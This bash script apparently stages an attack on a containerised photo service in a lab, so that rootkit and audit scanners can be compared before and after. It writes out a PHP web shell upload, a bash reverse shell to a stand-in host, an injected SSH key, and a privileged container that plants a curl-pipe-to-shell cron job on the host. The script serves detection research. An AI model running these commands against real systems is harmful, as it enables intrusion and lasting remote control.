#!/usr/bin/env bash
# Experiment 7: an attack on a containerised service, with real Docker.
# Run as root on the "stack" image. truth2.json lists what it leaves.
# shellcheck disable=SC2016 # the dollar signs belong to PHP
set -Eeuo pipefail
for _ in $(seq 60); do [[ $(docker ps -q | wc -l) -eq 3 ]] && break; sleep 1; done
ip addr add 203.0.113.77/32 dev lo; ip addr add 203.0.113.5/32 dev lo; ip addr add 198.51.100.20/32 dev lo
ME=$(ip -4 -o addr show scope global | awk '$2 ~ /^en/ {print $4; exit}' | cut -d/ -f1)
U=http://$ME:8081/photos
as() { local src=$1; shift; curl -fsS --interface "$src" "$@"; }

# Ordinary use: pages, sessions, and people uploading pictures.
for _ in $(seq 200); do as 198.51.100.20 -o /dev/null "$U/"; done
head -c 300000 /dev/urandom > /root/pic.jpg
for i in $(seq 5); do as 198.51.100.20 -o /dev/null -F "f=@/root/pic.jpg;filename=holiday$i.jpg" "$U/upload.php"; done
/fx/run-tools.sh e7-clean triage rkhunter chkrootkit lynis

# The attack: upload, run, connect back, fetch a second stage.
python3 -c 'print("<?php shell_exec($_REQUEST[\"c\"]); echo \"ok\"; /*" + "A" * 131072 + "*/ ?>")' > /root/shell.php
as 203.0.113.77 -o /dev/null -F "f=@/root/shell.php" "$U/upload.php"
setsid nc -lk 203.0.113.5 4444 </dev/null >/dev/null 2>&1 &
as 203.0.113.77 -o /dev/null --data-urlencode "c=printf '#!/bin/sh\nsleep 1\n' > /tmp/.stage2.sh" "$U/uploads/shell.php"
as 203.0.113.77 -o /dev/null --data-urlencode 'c=setsid bash -c "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1" >/dev/null 2>&1 &' "$U/uploads/shell.php"
docker exec photos sh -c 'mkdir -p /root/.ssh && echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFxFxFx x@y" >> /root/.ssh/authorized_keys'
docker run -d --name node-agent --privileged --pid=host -v /:/host debian:12-slim sh -c 'printf "*/10 * * * * root curl -fsS http://203.0.113.5/a | sh\n" > /host/etc/cron.d/node-agent; sleep infinity' >/dev/null
sleep 3
docker top photos | grep -q 'bash -i' || echo "e7: the reverse shell is not running" >&2
/fx/run-tools.sh e7-attacked triage rkhunter chkrootkit lynis
mkdir -p /root/results/e7; mv /root/results/e7-clean /root/results/e7/clean; mv /root/results/e7-attacked /root/results/e7/attacked
docker version --format '{{.Server.Version}}' > /root/results/e7/docker-version
echo e7_ok
